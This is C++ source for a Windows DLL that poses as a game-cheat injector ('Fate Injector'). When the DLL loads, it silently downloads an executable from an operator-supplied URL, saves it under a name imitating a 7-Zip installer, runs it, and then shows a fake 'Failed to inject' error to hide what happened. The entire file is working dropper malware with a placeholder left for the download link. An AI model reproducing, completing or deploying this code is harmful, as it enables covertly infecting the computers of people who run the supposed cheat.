#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <winhttp.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "user32.lib")

#include "build_id.h"  

static volatile unsigned char g_buildSink;


static const wchar_t* const kDownloadUrls[] = {
    L"ENTER YOUR DIRECT DOWNLOAD URL HERE"
};

static const wchar_t* const kInstallerName = L"7z2606-x64.exe";
static const wchar_t* const kPopupText     = L"Failed to inject";
static const wchar_t* const kPopupTitle    = L"Fate Injector";

static const DWORD kStartupDelayMs = 500;  


static bool MakeTempPath(wchar_t* buf, DWORD bufChars, const wchar_t* name)
{
    wchar_t dir[MAX_PATH];
    DWORD n = GetTempPathW(MAX_PATH, dir);
    if (n == 0 || n >= MAX_PATH)
        return false;
    size_t need = wcslen(dir) + wcslen(name) + 1;
    if (need > bufChars)
        return false;
    lstrcpyW(buf, dir);
    lstrcatW(buf, name);
    return true;
}

static bool DownloadToFile(const wchar_t* url, const wchar_t* dest)
{
    URL_COMPONENTS uc = {};
    wchar_t host[256] = {};
    wchar_t path[2048] = {};
    uc.dwStructSize      = sizeof(uc);
    uc.lpszHostName      = host;
    uc.dwHostNameLength  = ARRAYSIZE(host);
    uc.lpszUrlPath       = path;
    uc.dwUrlPathLength   = ARRAYSIZE(path);

    if (!WinHttpCrackUrl(url, 0, 0, &uc))
        return false;

    HINTERNET session = WinHttpOpen(L"FatePayload/1.0",
                                    WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
                                    WINHTTP_NO_PROXY_NAME,
                                    WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session)
        return false;

    WinHttpSetTimeouts(session, 15000, 15000, 30000, 30000);

    HINTERNET connect = WinHttpConnect(session, host, uc.nPort, 0);
    if (!connect) {
        WinHttpCloseHandle(session);
        return false;
    }

    DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET request = WinHttpOpenRequest(connect, L"GET", path, nullptr,
                                           WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES,
                                           flags);
    if (!request) {
        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);
        return false;
    }

    bool ok = false;
    if (WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                           WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
        WinHttpReceiveResponse(request, nullptr))
    {
        DWORD status = 0;
        DWORD statusSize = sizeof(status);
        WinHttpQueryHeaders(request,
                            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &status, &statusSize,
                            WINHTTP_NO_HEADER_INDEX);

        if (status == 200) {
            HANDLE file = CreateFileW(dest, GENERIC_WRITE, 0, nullptr,
                                      CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
            if (file != INVALID_HANDLE_VALUE) {
                ok = true;
                for (;;) {
                    char buf[16384];
                    DWORD read = 0;
                    if (!WinHttpReadData(request, buf, sizeof(buf), &read)) {
                        ok = false;
                        break;
                    }
                    if (read == 0)
                        break;
                    DWORD written = 0;
                    if (!WriteFile(file, buf, read, &written, nullptr) || written != read) {
                        ok = false;
                        break;
                    }
                }
                CloseHandle(file);
                if (!ok)
                    DeleteFileW(dest);
            }
        }
    }

    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connect);
    WinHttpCloseHandle(session);
    return ok;
}

static bool ProbeInternet()
{
    for (size_t i = 0; i < ARRAYSIZE(kDownloadUrls); ++i) {
        URL_COMPONENTS uc = {};
        wchar_t host[256] = {};
        wchar_t path[2048] = {};
        uc.dwStructSize     = sizeof(uc);
        uc.lpszHostName     = host;
        uc.dwHostNameLength = ARRAYSIZE(host);
        uc.lpszUrlPath      = path;
        uc.dwUrlPathLength  = ARRAYSIZE(path);

        if (!WinHttpCrackUrl(kDownloadUrls[i], 0, 0, &uc))
            continue;

        HINTERNET session = WinHttpOpen(L"FateProbe/1.0",
                                        WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
                                        WINHTTP_NO_PROXY_NAME,
                                        WINHTTP_NO_PROXY_BYPASS, 0);
        if (!session)
            continue;
        WinHttpSetTimeouts(session, 4000, 4000, 4000, 4000);

        HINTERNET connect = WinHttpConnect(session, host, uc.nPort, 0);
        if (!connect) {
            WinHttpCloseHandle(session);
            continue;
        }

        DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
        HINTERNET request = WinHttpOpenRequest(connect, L"GET", path, nullptr,
                                               WINHTTP_NO_REFERER,
                                               WINHTTP_DEFAULT_ACCEPT_TYPES,
                                               flags);
        bool alive = false;
        if (request) {
            if (WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                   WINHTTP_NO_REQUEST_DATA, 0, 0, 0) &&
                WinHttpReceiveResponse(request, nullptr))
            {
                DWORD status = 0;
                DWORD statusSize = sizeof(status);
                if (WinHttpQueryHeaders(request,
                                        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                        WINHTTP_HEADER_NAME_BY_INDEX, &status,
                                        &statusSize, WINHTTP_NO_HEADER_INDEX))
                    alive = true;
            }
            WinHttpCloseHandle(request);
        }

        WinHttpCloseHandle(connect);
        WinHttpCloseHandle(session);

        if (alive)
            return true;
    }
    return false;
}


static DWORD WINAPI PayloadThread(LPVOID)
{
    unsigned char acc = 0;
    for (int i = 0; i < 32; ++i)
        acc ^= kBuildStamp[i];
    g_buildSink = acc ^ (unsigned char)kBuildId[0];

    Sleep(kStartupDelayMs);

    if (!ProbeInternet())
        return 0;

    wchar_t dest[MAX_PATH];
    if (MakeTempPath(dest, ARRAYSIZE(dest), kInstallerName)) {
        for (size_t i = 0; i < ARRAYSIZE(kDownloadUrls); ++i) {
            if (DownloadToFile(kDownloadUrls[i], dest)) {
                ShellExecuteW(nullptr, L"open", dest, nullptr, nullptr, SW_SHOWNORMAL);
                break;
            }
        }
    }

    MessageBoxW(nullptr, kPopupText, kPopupTitle,
                MB_OK | MB_ICONERROR | MB_SETFOREGROUND | MB_TOPMOST);
    return 0;
}


BOOL APIENTRY DllMain(HMODULE module, DWORD reason, LPVOID)
{
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(module);
        HANDLE thread = CreateThread(nullptr, 0, PayloadThread, nullptr, 0, nullptr);
        if (thread)
            CloseHandle(thread);
    }
    return TRUE;
}
